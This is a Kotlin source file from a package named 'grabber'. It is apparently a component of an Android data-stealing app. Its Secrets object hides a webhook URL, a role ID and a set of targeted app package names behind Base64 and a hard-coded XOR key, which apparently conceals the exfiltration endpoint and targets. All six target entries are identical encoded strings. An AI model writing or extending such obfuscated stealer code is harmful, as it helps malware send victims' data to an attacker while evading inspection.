package com.example.grabber

import android.util.Base64

object Secrets {
    private val key = byteArrayOf(0x5A, 0x3C, 0x71, 0x2E, 0x19, 0x44, 0x6B, 0x28, 0x33, 0x7F, 0x0D, 0x52, 0x61, 0x4A, 0x1C, 0x66)

    private fun dec(b64: String): String {
        val data = Base64.decode(b64, Base64.NO_WRAP)
        val out = ByteArray(data.size)
        for (i in data.indices) out[i] = (data[i].toInt() xor key[i % key.size].toInt()).toByte()
        return String(out, Charsets.UTF_8)
    }

    val WEBHOOK: String get() = dec("FkxAUQgHUngEAwlaAAdDVx5XSwYWAQp/VkJbGwBDDA8XWARXXlJXHwdWXABeAgNfBAdTQw4YBhkVBkwNBENSSAAEAwQNBUAOUAdLQllaDwVe")
    val ROLE_ID: String get() = dec("DBcXAw0UHwAWEw==")

    val TARGET_PACKAGES: Set<String> get() = setOf(
        dec("GxQHA0xHABIXAQIGQAUTBw=="),
        dec("GxQHA0xHABIXAQIGQAUTBw=="),
        dec("GxQHA0xHABIXAQIGQAUTBw=="),
        dec("GxQHA0xHABIXAQIGQAUTBw=="),
        dec("GxQHA0xHABIXAQIGQAUTBw=="),
        dec("GxQHA0xHABIXAQIGQAUTBw==")
    )
}
